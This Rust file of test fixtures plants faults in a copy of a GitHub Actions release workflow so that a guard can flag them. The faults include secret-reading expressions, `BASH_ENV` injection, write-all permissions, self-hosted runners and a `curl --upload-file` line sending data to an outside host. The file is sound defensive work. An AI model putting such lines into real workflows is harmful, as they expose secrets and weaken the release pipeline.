// SPDX-License-Identifier: MIT OR Apache-2.0
//! The faults that `planted.rs` plants in a copy of the release's workflow,
//! a table for each way in: each a text of the committed workflow, what it
//! is replaced by, and the sentences that the planted workflow gives.

/// The variable that the guard's step reads the ref through.
const REF_ENV: &str = "          REF: ${{ github.ref }}\n";

/// The guard's step, by its first line.
const REF_STEP: &str = "      - name: Refuse every ref but main\n";

/// The time limit and the permissions of the job `notices`.
const NOTICES_PERMISSIONS: &str =
    "    timeout-minutes: 15\n    permissions:\n      contents: read\n";

/// The `env`, the outputs and the checkout of the job `notices`.
const NOTICES_HEAD: &str = "      TOOLS: cargo-about\n      TRIPLE: x86_64-unknown-linux-gnu\n    outputs:\n      artifact: ${{ steps.keep.outputs.artifact-id }}\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n";

/// The last line of the script that writes the notices.
const NOTICES_LINE: &str = "          grep -c . release-out/program/THIRD-PARTY-NOTICES.txt release-out/module/THIRD-PARTY-NOTICES.txt\n";

/// The description of the one input of the workflow's trigger, as
/// committed.
macro_rules! description {
    () => {
        "Publish the release or the alpha that the commit states, after the approval of the environment release: ordy and then ordy-api to Python's package index, then the GitHub release and its tag. A run on main alone may; unticked, the run is a dry run."
    };
}

/// The workflow's one trigger, as committed, with its one input.
const ON: &str = concat!(
    "on:\n  workflow_dispatch:\n    inputs:\n      publish:\n        description: \"",
    description!(),
    "\"\n        type: boolean\n        default: false\n"
);

/// The run's token, as the step that makes the GitHub release reads it.
pub(super) const TOKEN: &str = "          GH_TOKEN: ${{ github.token }}\n";

/// A planted fault: a text of the committed workflow, what it is replaced
/// by, and the sentences that the planted workflow gives.
pub(super) type Planted = (&'static str, &'static str, &'static [&'static str]);

/// The variables that an `env` sets where its list does not hold them, and an
/// `env` given as no map.
pub(super) const VARIABLES: [Planted; 7] = [
    (
        REF_ENV,
        "          REF: ${{ github.ref }}\n          TOOLS: \"dist zig\"\n",
        &["a step of `ref` sets `TOOLS` in its `env`"],
    ),
    (
        REF_ENV,
        "          REF: ${{ github.ref }}\n          TRIPLE: x86_64-unknown-linux-gnu\n",
        &["a step of `ref` sets `TRIPLE` in its `env`"],
    ),
    (
        "env:\n  CARGO_TERM_COLOR: never\n",
        "env:\n  CARGO_TERM_COLOR: never\n  TOOLS: dist\n",
        &["the workflow sets `TOOLS` in its `env`"],
    ),
    (
        "env:\n  CARGO_TERM_COLOR: never\n",
        "env:\n  CARGO_TERM_COLOR: never\n  BASH_ENV: ./tools/publish.sh\n",
        &["the workflow sets `BASH_ENV` in its `env`"],
    ),
    (
        NOTICES_HEAD,
        "      TOOLS: cargo-about\n      BASH_ENV: ./tools/publish.sh\n      TRIPLE: x86_64-unknown-linux-gnu\n    outputs:\n      artifact: ${{ steps.keep.outputs.artifact-id }}\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n",
        &["the job `notices` sets `BASH_ENV` in its `env`"],
    ),
    (
        "      - name: Refuse every ref but main\n        env:\n          REF: ${{ github.ref }}\n",
        "      - name: Refuse every ref but main\n        env: REF\n",
        &["a step of `ref` gives `env` as \"REF\", where it is a map"],
    ),
    (
        "env:\n  CARGO_TERM_COLOR: never\n  CARGO_INCREMENTAL: \"0\"\n",
        "env: [CARGO_TERM_COLOR]\n",
        &["the workflow gives `env` as [\"CARGO_TERM_COLOR\"], where it is a map"],
    ),
];

/// The secrets and contexts that an expression or a condition reads.
pub(super) const EXPRESSIONS: [Planted; 9] = [
    (
        REF_ENV,
        "          REF: ${{ github.ref }}\n          KEY: ${{ SECRETS.KEY }}\n",
        &[
            "a step of `ref` sets `KEY` in its `env`",
            "the workflow holds the expression `${{ SECRETS.KEY }}`, which is none of the list",
        ],
    ),
    (
        REF_ENV,
        "          REF: ${{ github.ref }}\n          KEY: ${{ Secrets['KEY'] }}\n",
        &[
            "a step of `ref` sets `KEY` in its `env`",
            "the workflow holds the expression `${{ Secrets['KEY'] }}`, which is none of the list",
        ],
    ),
    (
        REF_ENV,
        "          REF: ${{ github.ref }}\n          CTX: ${{ toJSON(github) }}\n",
        &[
            "a step of `ref` sets `CTX` in its `env`",
            "the workflow holds the expression `${{ toJSON(github) }}`, which is none of the list",
        ],
    ),
    (
        REF_ENV,
        "          REF: ${{ github.ref }}\n          T: ${{ github['token'] }}\n",
        &[
            "a step of `ref` sets `T` in its `env`",
            "the workflow holds the expression `${{ github['token'] }}`, which is none of the list",
        ],
    ),
    (
        REF_ENV,
        "          REF: ${{ github.ref }}\n          KEY: ${{ secrets.KEY }}\n",
        &[
            "a step of `ref` sets `KEY` in its `env`",
            "the workflow holds the expression `${{ secrets.KEY }}`, which is none of the list",
        ],
    ),
    (
        REF_ENV,
        "          REF: ${{ github.ref }}\n          KEY: \"\\x24{{ secrets.KEY }}\"\n",
        &[
            "a step of `ref` sets `KEY` in its `env`",
            "the workflow holds the expression `${{ secrets.KEY }}`, which is none of the list",
        ],
    ),
    (
        NOTICES_HEAD,
        "      TOOLS: cargo-about\n      KEY: ${{ secrets.KEY }}\n      TRIPLE: x86_64-unknown-linux-gnu\n    outputs:\n      artifact: ${{ steps.keep.outputs.artifact-id }}\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n",
        &[
            "the job `notices` sets `KEY` in its `env`",
            "the workflow holds the expression `${{ secrets.KEY }}`, which is none of the list",
        ],
    ),
    (
        NOTICES_HEAD,
        "      TOOLS: cargo-about\n      TRIPLE: x86_64-unknown-linux-gnu\n    outputs:\n      artifact: ${{ secrets.KEY }}\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n",
        &["the workflow holds the expression `${{ secrets.KEY }}`, which is none of the list"],
    ),
    (
        "        if: ${{ always() }}\n",
        "        if: secrets.KEY != ''\n",
        &[
            "a step of `installers` runs on the condition \"secrets.KEY != ''\", which is none of the list",
        ],
    ),
];

/// The triggers: six that are not a start by hand with its one input, as
/// committed, and two spellings of that one, which give nothing.
pub(super) const TRIGGERS: [Planted; 8] = [
    (
        ON,
        "on: [workflow_dispatch, workflow_call]\n",
        &[
            "the workflow starts on [\"workflow_dispatch\",\"workflow_call\"], and not by hand alone, with the inputs of its list",
        ],
    ),
    (
        ON,
        "on:\n  workflow_dispatch:\n  workflow_call:\n",
        &[
            "the workflow starts on {\"workflow_dispatch\":null,\"workflow_call\":null}, and not by hand alone, with the inputs of its list",
        ],
    ),
    (
        ON,
        "on: workflow_dispatch\n",
        &[
            "the workflow starts on \"workflow_dispatch\", and not by hand alone, with the inputs of its list",
        ],
    ),
    (
        ON,
        "on:\n  workflow_dispatch:\n    inputs:\n      publish:\n        type: boolean\n        default: true\n",
        &[
            "the workflow starts on {\"workflow_dispatch\":{\"inputs\":{\"publish\":{\"type\":\"boolean\",\"default\":true}}}}, and not by hand alone, with the inputs of its list",
        ],
    ),
    (
        ON,
        "on:\n  workflow_dispatch:\n    inputs:\n      x:\n        type: string\n",
        &[
            "the workflow starts on {\"workflow_dispatch\":{\"inputs\":{\"x\":{\"type\":\"string\"}}}}, and not by hand alone, with the inputs of its list",
        ],
    ),
    (
        ON,
        "on:\n  workflow_dispatch:\n  push:\n    tags: [\"v*\"]\n",
        &[
            "the workflow starts on {\"workflow_dispatch\":null,\"push\":{\"tags\":[\"v*\"]}}, and not by hand alone, with the inputs of its list",
        ],
    ),
    (
        ON,
        concat!(
            "on: {workflow_dispatch: {inputs: {publish: {default: false, type: boolean, description: \"",
            description!(),
            "\"}}}}\n"
        ),
        &[],
    ),
    (
        ON,
        concat!(
            "\"on\":\n  \"workflow_dispatch\":\n    \"inputs\":\n      \"publish\": {\"type\": \"boolean\", \"default\": false, \"description\": \"",
            description!(),
            "\"}\n"
        ),
        &[],
    ),
];

/// The permissions and environments granted beyond the lists.
pub(super) const GRANTS: [Planted; 8] = [
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n    Environment: release\n",
        &["the job `notices` states `Environment`"],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n    \"environment\": release\n",
        &["the job `notices` states `environment`"],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n      ID-TOKEN: write\n",
        &[
            "the job `notices` is granted {\"contents\":\"read\",\"ID-TOKEN\":\"write\"}, where it is granted `contents: read` alone",
        ],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n      id-token: write\n",
        &[
            "the job `notices` is granted {\"contents\":\"read\",\"id-token\":\"write\"}, where it is granted `contents: read` alone",
        ],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions: ${{ fromJSON(vars.P) }}\n",
        &[
            "the job `notices` is granted \"${{ fromJSON(vars.P) }}\", where it is granted `contents: read` alone",
            "the workflow holds the expression `${{ fromJSON(vars.P) }}`, which is none of the list",
        ],
    ),
    (
        "permissions: {}\n",
        "permissions: write-all\n",
        &["the workflow grants \"write-all\" at its top, where it grants nothing"],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n      id-token: write\n    permissions:\n      contents: read\n",
        &["the workflow does not read as a map"],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n    <<: {environment: release}\n",
        &["the job `notices` states `environment`"],
    ),
];

/// The keys that the lists do not hold, and a shell other than bash.
pub(super) const KEYS: [Planted; 9] = [
    (
        "      - name: Refuse every ref but main\n        env:\n",
        "      - name: Refuse every ref but main\n        shell: uv publish --dry-run {0}\n        env:\n",
        &["a step of `ref` states `shell`"],
    ),
    (
        "jobs:\n",
        "jobs:\n  called:\n    permissions:\n      contents: read\n    uses: ./.github/workflows/publish.yml\n",
        &[
            "the job `called` states `uses`",
            "the job `called` gives `steps` as null, where it is a list",
            "the job `called` runs on null, which is no hosted runner of the list",
        ],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n    secrets: inherit\n",
        &["the job `notices` states `secrets`"],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n    container: alpine\n",
        &["the job `notices` states `container`"],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n    services:\n      s:\n        image: x\n",
        &["the job `notices` states `services`"],
    ),
    (
        "permissions: {}\n",
        "permissions: {}\ndefaults:\n  run:\n    shell: bash\n",
        &["the workflow states `defaults` at its top"],
    ),
    (
        "permissions: {}\n",
        "permissions: {}\nrun-name: ${{ secrets.KEY }}\n",
        &[
            "the workflow states `run-name` at its top",
            "the workflow holds the expression `${{ secrets.KEY }}`, which is none of the list",
        ],
    ),
    (
        NOTICES_PERMISSIONS,
        "    timeout-minutes: 15\n    permissions:\n      contents: read\n    if: ${{ always() }}\n",
        &["the job `notices` states `if`"],
    ),
    (
        "  windows-arm:\n    needs: [ref, windows]\n    runs-on: windows-11-arm\n    timeout-minutes: 30\n    permissions:\n      contents: read\n    defaults:\n      run:\n        shell: bash\n",
        "  windows-arm:\n    needs: [ref, windows]\n    runs-on: windows-11-arm\n    timeout-minutes: 30\n    permissions:\n      contents: read\n    defaults:\n      run:\n        shell: pwsh\n",
        &[
            "the job `windows-arm` gives `defaults` as {\"run\":{\"shell\":\"pwsh\"}}, where it gives `{\"run\":{\"shell\":\"bash\"}}` alone",
        ],
    ),
];

/// The actions, and the forms of `with`, that the lists do not hold.
pub(super) const ACTIONS: [Planted; 7] = [
    (
        REF_STEP,
        "      - uses: ./.github/actions/publish\n      - name: Refuse every ref but main\n",
        &["a step of `ref` uses \"./.github/actions/publish\", which is no action of the list"],
    ),
    (
        NOTICES_HEAD,
        "      TOOLS: cargo-about\n      TRIPLE: x86_64-unknown-linux-gnu\n    outputs:\n      artifact: ${{ steps.keep.outputs.artifact-id }}\n    steps:\n      - uses: actions/checkout@1111111111111111111111111111111111111111 # v7.0.1\n        with:\n          persist-credentials: false\n",
        &[
            "a step of `notices` uses \"actions/checkout@1111111111111111111111111111111111111111\", which is no action of the list",
        ],
    ),
    (
        NOTICES_HEAD,
        "      TOOLS: cargo-about\n      TRIPLE: x86_64-unknown-linux-gnu\n    outputs:\n      artifact: ${{ steps.keep.outputs.artifact-id }}\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: true\n",
        &[
            "a step of `notices` gives its action {\"persist-credentials\":true}, which is not the form of `with` that the list gives it",
        ],
    ),
    (
        NOTICES_HEAD,
        "      TOOLS: cargo-about\n      TRIPLE: x86_64-unknown-linux-gnu\n    outputs:\n      artifact: ${{ steps.keep.outputs.artifact-id }}\n    steps:\n      - uses: actions/checkout@3d3c42e5aac5ba805825da76410c181273ba90b1 # v7.0.1\n        with:\n          persist-credentials: false\n          token: x\n",
        &[
            "a step of `notices` gives its action {\"persist-credentials\":false,\"token\":\"x\"}, which is not the form of `with` that the list gives it",
        ],
    ),
    (
        "          name: notices\n          path: release-out\n          retention-days: 1\n",
        "          name: notices\n          path: release-out\n          retention-days: 2\n",
        &[
            "a step of `notices` gives its action {\"name\":\"notices\",\"path\":\"release-out\",\"retention-days\":2,\"if-no-files-found\":\"error\"}, which is not the form of `with` that the list gives it",
        ],
    ),
    (
        "          name: notices\n          path: release-out\n          retention-days: 1\n",
        "          name: notices\n          path: release-out\n          overwrite: true\n          retention-days: 1\n",
        &[
            "a step of `notices` gives its action {\"name\":\"notices\",\"path\":\"release-out\",\"overwrite\":true,\"retention-days\":1,\"if-no-files-found\":\"error\"}, which is not the form of `with` that the list gives it",
        ],
    ),
    (
        "      - name: Fetch what the Linux job built, by its id\n        uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          artifact-ids: ${{ needs.linux.outputs.artifact }}\n          path: release-in/linux\n",
        "      - name: Fetch what the Linux job built, by its id\n        uses: actions/download-artifact@9000827ccba6bdab643e8b6fd33ac0654aef8333 # v8.0.2\n        with:\n          artifact-ids: ${{ needs.linux.outputs.artifact }}\n          path: release-in/linux\n          name: linux\n",
        &[
            "a step of `linux-arm` gives its action {\"artifact-ids\":\"${{ needs.linux.outputs.artifact }}\",\"path\":\"release-in/linux\",\"name\":\"linux\"}, which is not the form of `with` that the list gives it",
        ],
    ),
];

/// The runners that the lists do not hold.
pub(super) const RUNNERS: [Planted; 4] = [
    (
        "  notices:\n    needs: ref\n    runs-on: ubuntu-26.04\n",
        "  notices:\n    needs: ref\n    runs-on: [self-hosted, linux]\n",
        &[
            "the job `notices` runs on [\"self-hosted\",\"linux\"], which is no hosted runner of the list",
        ],
    ),
    (
        "  notices:\n    needs: ref\n    runs-on: ubuntu-26.04\n",
        "  notices:\n    needs: ref\n    runs-on: ubuntu-22.04\n",
        &["the job `notices` runs on \"ubuntu-22.04\", which is no hosted runner of the list"],
    ),
    (
        "  notices:\n    needs: ref\n    runs-on: ubuntu-26.04\n",
        "  notices:\n    needs: ref\n    runs-on: ubuntu-latest\n",
        &["the job `notices` runs on \"ubuntu-latest\", which is no hosted runner of the list"],
    ),
    (
        "  windows:\n    needs: [ref, notices]\n    runs-on: windows-2025\n",
        "  windows:\n    needs: [ref, notices]\n    runs-on: windows-latest\n",
        &["the job `windows` runs on \"windows-latest\", which is no hosted runner of the list"],
    ),
];

/// The plain spellings of an upload that the tripwire finds.
pub(super) const UPLOADS: [Planted; 2] = [
    (
        NOTICES_LINE,
        "          grep -c . release-out/program/THIRD-PARTY-NOTICES.txt release-out/module/THIRD-PARTY-NOTICES.txt\n          uv publish release-out/*\n",
        &["a script of `notices` holds `uv publish`"],
    ),
    (
        NOTICES_LINE,
        "          grep -c . release-out/program/THIRD-PARTY-NOTICES.txt release-out/module/THIRD-PARTY-NOTICES.txt\n          curl --upload-file x https://example.org/\n",
        &["a script of `notices` sends with `curl --upload-file`"],
    ),
];
